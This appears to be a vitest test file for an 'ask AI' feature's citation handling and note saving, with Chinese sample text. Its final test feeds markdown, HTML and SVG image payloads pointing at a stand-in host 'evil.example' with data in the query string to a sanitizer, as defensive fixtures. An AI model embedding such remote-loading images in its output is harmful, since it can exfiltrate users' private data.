import { describe, expect, it } from "vitest";
import { citationsOf, noteOf, stepCounts } from "../src/ask/citations";
import { renderMarkdown } from "../src/cards/markdown";
import { citeView, nameView } from "../src/ask/citations";

describe("問 AI's citations", () => {
  it("numbers each source once, in the order it is first cited", () => {
    const md = "複利[[a1|致富心態 p.48]]，白板[[s1|投資]]；又是[[a1|致富心態]]。表格 [[h1\\|畫線]]";
    expect(citationsOf(md)).toEqual([
      { id: "a1", n: 1, label: "致富心態 p.48" },
      { id: "s1", n: 2, label: "投資" },
      { id: "h1", n: 3, label: "畫線" },
    ]);
    expect(citationsOf("沒有出處")).toEqual([]);
  });

  it("draws a mention as its number, the name kept as its title", () => {
    const md = "甲[[a1|致富心態]]乙[[s1|投資]]丙[[a1|致富心態]]";
    const html = renderMarkdown(md, citeView(citationsOf(md)));
    const doc = new DOMParser().parseFromString(html, "text/html");
    const cites = [...doc.querySelectorAll("a.ask-cite")].map((a) => [a.textContent, a.getAttribute("data-mention"), a.getAttribute("title")]);
    expect(cites).toEqual([["1", "a1", "致富心態"], ["2", "s1", "投資"], ["1", "a1", "致富心態"]]);
  });

  it("keeps a mention's name in its sentence for a day's review", () => {
    const html = renderMarkdown("你在讀《[[b1|致富心態]]》", nameView);
    const doc = new DOMParser().parseFromString(html, "text/html");
    expect(doc.body.textContent!.trim()).toBe("你在讀《致富心態》");
    expect(doc.querySelector("a.ask-name")!.getAttribute("data-mention")).toBe("b1");
  });

  it("makes a note of the question and the answer, with its sources listed", () => {
    expect(noteOf("  複利在我讀過的書裡\n怎麼說？ ", "答[[a1|致富心態]]。", "出處")).toEqual({
      title: "複利在我讀過的書裡 怎麼說？",
      body: "答[[a1|致富心態]]。\n\n## 出處\n\n1. [[a1|致富心態]]\n",
    });
    expect(noteOf("x".repeat(200), "沒有出處", "出處")).toEqual({ title: "x".repeat(120), body: "沒有出處" });
  });

  it("counts where it looked and what it read", () => {
    const step = (tool: string, ok = true) => ({ tool, summary: "", ok });
    expect(stepCounts([step("search"), step("search"), step("read_other_article"), step("read_other_space"),
      step("read_highlights"), step("read_book"), step("lookup"), step("read_other_article", false)])).toEqual({ searched: 2, read: 4, web: 0 });
    // 搜尋網路 (2026-12-20): the web's searches counted on their own
    expect(stepCounts([step("web_search"), step("web_search"), step("search")])).toEqual({ searched: 1, read: 0, web: 2 });
  });
});

describe("an answer kept as a note", () => {
  it("keeps the site's own images, and only the words of anything that would load from elsewhere", () => {
    const body = (md: string) => noteOf("q", md, "出處").body;
    const evil = "https://evil.example/?d=x";
    expect(body(`a ![圖](/api/files/f1/display) b ![外](${evil} "t") c`)).toBe("a ![圖](/api/files/f1/display) b 外 c");
    expect(body(`![r][ref]\n\n[ref]: ${evil}`)).toBe(`r\n\n[ref]: ${evil}`);
    expect(body(`x <img src="${evil}"> <video src="https://e.example/v"></video> y`)).toBe("x   y");
    expect(body("看 ![](https://evil.example/?d=秘密) [[a1|文章]]")).not.toContain("evil.example");
    for (const md of [
      `![a[b]c](${evil})`, `![a\\]b](${evil})`, `![a](${evil} "a\\"b")`, `![ref]\n\n[ref]: ${evil}`, `![x](\n${evil})`, `![x](${evil}((a)))`,
      `<table background="${evil}"><tr><td background="${evil}">x</td></tr></table>`,
      `<svg><rect mask="url(${evil})" fill="red"/></svg>`, `<svg><filter><feImage href="${evil}"/></filter></svg>`,
    ]) expect(renderMarkdown(body(md)), md).not.toMatch(/<[^a>][^>]*evil/);
  });
});
